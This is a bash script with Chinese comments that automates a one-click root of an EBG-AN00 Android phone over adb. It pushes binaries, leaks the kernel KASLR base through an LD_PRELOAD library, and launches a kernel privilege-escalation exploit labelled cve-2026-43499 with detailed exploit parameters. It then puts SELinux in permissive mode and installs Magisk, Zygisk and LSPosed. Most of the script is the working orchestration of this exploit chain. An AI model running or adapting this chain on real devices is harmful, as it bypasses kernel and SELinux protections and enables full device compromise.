#!/usr/bin/env bash
# =============================================================================
# EBG-AN00 一键复原：重启 -> root -> SELinux permissive -> Magisk -> Zygisk -> LSPosed
#
#   bash repro/oneclick.sh                 # 重启并复原（默认）
#   bash repro/oneclick.sh --no-reboot     # 本 boot 已 root，只补装后面几层
#
# 依赖：adb 在 PATH（或设 REPRO_ADB），设备已开 USB 调试。
# =============================================================================
set -u
export MSYS_NO_PATHCONV=1

# adb 定位：REPRO_ADB > 常见安装路径 > PATH
if [ -z "${REPRO_ADB:-}" ]; then
  for c in /d/mate/tools/platform-tools/adb "$HOME/AppData/Local/Android/Sdk/platform-tools/adb.exe" adb; do
    if command -v "$c" >/dev/null 2>&1 || [ -x "$c" ]; then REPRO_ADB="$c"; break; fi
  done
fi
REPRO_ADB="${REPRO_ADB:-adb}"
export PATH="$(dirname "$REPRO_ADB"):$PATH"

HERE="$(cd "$(dirname "$0")" && pwd)"
ROOT="$(dirname "$HERE")"
BIN="$HERE/bin"
PAYLOAD="$HERE/payload"
RDIR=/data/local/tmp/magisk-adb
HU=/data/local/tmp/hu
LOG="$ROOT/logs/oneclick_$(date +%Y%m%d_%H%M%S).log"
mkdir -p "$ROOT/logs"

say(){ printf '%s\n' "$*" | tee -a "$LOG"; }
# Windows 版 adb 不认 /d/... 这类 MSYS 路径，push 前先转成 Windows 路径
adbp(){ local src="$1" dst="$2"; command -v cygpath >/dev/null 2>&1 && src="$(cygpath -w "$src")"; "$REPRO_ADB" push "$src" "$dst"; }
step(){ say ""; say "==== $* ===="; }
hrun(){ "$REPRO_ADB" shell "$HU -c \"$1\"" 2>&1 | tr -d '\r'; }
uptime_s(){ "$REPRO_ADB" shell 'cut -d" " -f1 /proc/uptime' 2>/dev/null | tr -d '\r' | cut -d. -f1; }
wait_boot(){ local bc=""; for i in $(seq 1 60); do bc=$("$REPRO_ADB" shell getprop sys.boot_completed 2>/dev/null | tr -d '\r'); [ "$bc" = "1" ] && break; sleep 5; done; echo "$bc"; }
wait_root(){ local i; for i in $(seq 1 30); do case "$("$REPRO_ADB" shell "$HU -c id 2>/dev/null" | tr -d '\r')" in *uid=0*) return 0 ;; esac; sleep 5; done; return 1; }
zygote_maps(){
  local zp; zp=$("$REPRO_ADB" shell "$HU -c \"pidof zygote64\"" 2>/dev/null | tr -d '\r' | awk '{print $1}')
  [ -z "$zp" ] && { echo 0; return; }
  "$REPRO_ADB" shell "$HU -c \"grep -ci zygisk /proc/$zp/maps\"" 2>/dev/null | tr -d '\r' | tr -dc '0-9'
}

DO_REBOOT=1
for a in "$"; do case "$a" in --no-reboot) DO_REBOOT=0 ;; esac; done
say "日志: $LOG"

step "0/6 检查设备"
"$REPRO_ADB" kill-server >/dev/null 2>&1; "$REPRO_ADB" start-server >/dev/null 2>&1
st=""; for i in $(seq 1 30); do st=$("$REPRO_ADB" get-state 2>/dev/null | tr -d '\r'); [ "$st" = "device" ] && break; sleep 2; done
[ "$st" = "device" ] || { say "!! adb 看不到设备：检查 USB 调试授权"; exit 2; }
ALREADY=0; case "$("$REPRO_ADB" shell "$HU -c id 2>/dev/null" | tr -d '\r')" in *uid=0*) ALREADY=1 ;; esac
say "uptime=$(uptime_s)s  relay_root=$ALREADY"

if [ "$ALREADY" != "1" ] || [ "$DO_REBOOT" = "1" ]; then
  if [ "$DO_REBOOT" = "1" ]; then
    step "1/6 重启（脚本主动 reboot）"
    "$REPRO_ADB" reboot; sleep 35; say "boot_completed=$(wait_boot) uptime=$(uptime_s)"
  else
    step "1/6 跳过重启"
  fi

  step "2/6 推二进制 + 泄露 KASLR"
  adbp "$BIN/cve-2026-43499" /data/local/tmp/cve_ebg.so >/dev/null 2>&1
  adbp "$BIN/hu" /data/local/tmp/hu >/dev/null 2>&1
  adbp "$BIN/slide-ebg.so" /data/local/tmp/slideonly.so >/dev/null 2>&1
  "$REPRO_ADB" shell 'chmod 755 /data/local/tmp/cve_ebg.so /data/local/tmp/hu /data/local/tmp/slideonly.so; rm -f /data/local/tmp/exp.log /data/local/tmp/.cve_miscfops_poison /data/local/tmp/slideout.log'
  "$REPRO_ADB" shell "cd /data/local/tmp; HKIP_GATE_PATH_ENV=/data/local/tmp/.hkip_oc FOPS_PAGE_DRY_RUN=1 LD_PRELOAD=/data/local/tmp/slideonly.so /system/bin/true > /data/local/tmp/slideout.log 2>&1"
  BASE=$("$REPRO_ADB" shell 'grep -a "slide-kaslr-ok" /data/local/tmp/slideout.log | tail -1' | tr -d '\r' | sed -n 's/.*base=\([0-9a-f]*\).*/\1/p')
  say "slide base=${BASE:-<空>}"; [ -z "${BASE:-}" ] && { say "!! slide 泄露失败"; exit 3; }

  step "3/6 内核提权（SVC_PERM=1）"
  ENV="LD_PRELOAD=/data/local/tmp/cve_ebg.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=2 SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 SLIDE_BASE=0x$BASE /system/bin/true"
  "$REPRO_ADB" shell "cd /data/local/tmp; nohup setsid sh -c '$ENV' > /data/local/tmp/run.out 2>&1 < /dev/null & echo launched"
  wait_root || { say "!! 提权失败，见 /data/local/tmp/exp.log"; exit 4; }
  say "root OK"
else
  step "1-3/6 已有 root，跳过重启与提权"
fi

step "4/6 Magisk live 安装（detached：setup 会 stop 框架并掐断 adbd）"
if [ ! -f "$RDIR/magisk" ]; then
  say "payload 缺失，从仓库推送"
  "$REPRO_ADB" shell "mkdir -p $RDIR/assets"
  for f in magisk magisk32 magiskboot magiskinit magiskpolicy busybox; do
    adbp "$PAYLOAD/magisk-payload/arm64-v8a/$f" "$RDIR/$f" >/dev/null 2>&1
  done
  for f in addon.d.sh app_functions.sh boot_patch.sh module_installer.sh uninstaller.sh util_functions.sh; do
    adbp "$PAYLOAD/magisk-payload/assets/$f" "$RDIR/assets/$f" >/dev/null 2>&1
  done
  adbp "$PAYLOAD/magisk-43499-device.sh" "$RDIR/setup.sh" >/dev/null 2>&1
fi
hrun "chmod -R 755 $RDIR" >/dev/null 2>&1
adbp "$HERE/zy0.sh" /data/local/tmp/zy0.sh >/dev/null 2>&1
adbp "$HERE/oc_setup.sh" /data/local/tmp/oc_setup.sh >/dev/null 2>&1
adbp "$HERE/oc_zygisk.sh" /data/local/tmp/oc_zygisk.sh >/dev/null 2>&1
hrun "chmod 755 /data/local/tmp/oc_setup.sh /data/local/tmp/oc_zygisk.sh /data/local/tmp/zy0.sh"
hrun "sh /data/local/tmp/zy0.sh" >/dev/null 2>&1 || true
hrun "setsid sh /data/local/tmp/oc_setup.sh > /data/local/tmp/oc_setup.log 2>&1 < /dev/null &"
MAG=""
for i in $(seq 1 30); do
  sleep 5
  MAG=$(hrun '/debug_ramdisk/magisk -v 2>/dev/null' | head -1)
  [ -n "$MAG" ] && break
done
say "magisk=${MAG:-<空>}"
[ -z "${MAG:-}" ] && say "!! Magisk 安装失败，看 /data/local/tmp/oc_setup.log（多半是 permissive 已失效）"

step "5/6 Zygisk + LSPosed"
ZN=0
for attempt in 1 2 3; do
  hrun "rm -f /data/adb/modules/zygisksu/disable /data/adb/zygisksu/.abort_msg" >/dev/null 2>&1
  hrun "setsid sh /data/local/tmp/oc_zygisk.sh > /data/local/tmp/oc_zygisk.log 2>&1 < /dev/null &"
  for i in $(seq 1 18); do
    sleep 5
    ZN=$(zygote_maps); ZN=${ZN:-0}
    [ "$ZN" != "0" ] && break
  done
  say "  Zygisk 尝试 $attempt/3 -> zygote maps = $ZN"
  [ "$ZN" != "0" ] && break
done
say "Zygisk : libzygisk 段 = ${ZN:-0}"
say "LSPosed: $(hrun 'ps -A -o PID,NAME | grep -w lspd' | tr '\n' ' ')"

step "6/6 自检"
say "su        : $("$REPRO_ADB" shell 'su -c id 2>/dev/null' | tr -d '\r')"
say "magisk    : $("$REPRO_ADB" shell '/debug_ramdisk/magisk -v 2>/dev/null' | tr -d '\r')"
say "permissive: $(hrun 'mkdir -p /data/local/tmp/mtc && mount -t tmpfs none /data/local/tmp/mtc && echo MOUNT_OK && umount /data/local/tmp/mtc; rmdir /data/local/tmp/mtc 2>/dev/null' | tr '\n' ' ')"
say "boot magic: $(hrun 'dd if=/dev/block/by-name/boot bs=8 count=1 2>/dev/null | od -An -c' | tr -s ' ')"
say "modules   : $(hrun 'ls /data/adb/modules' | tr '\n' ' ')"
say ""
say "== 完成（$LOG）=="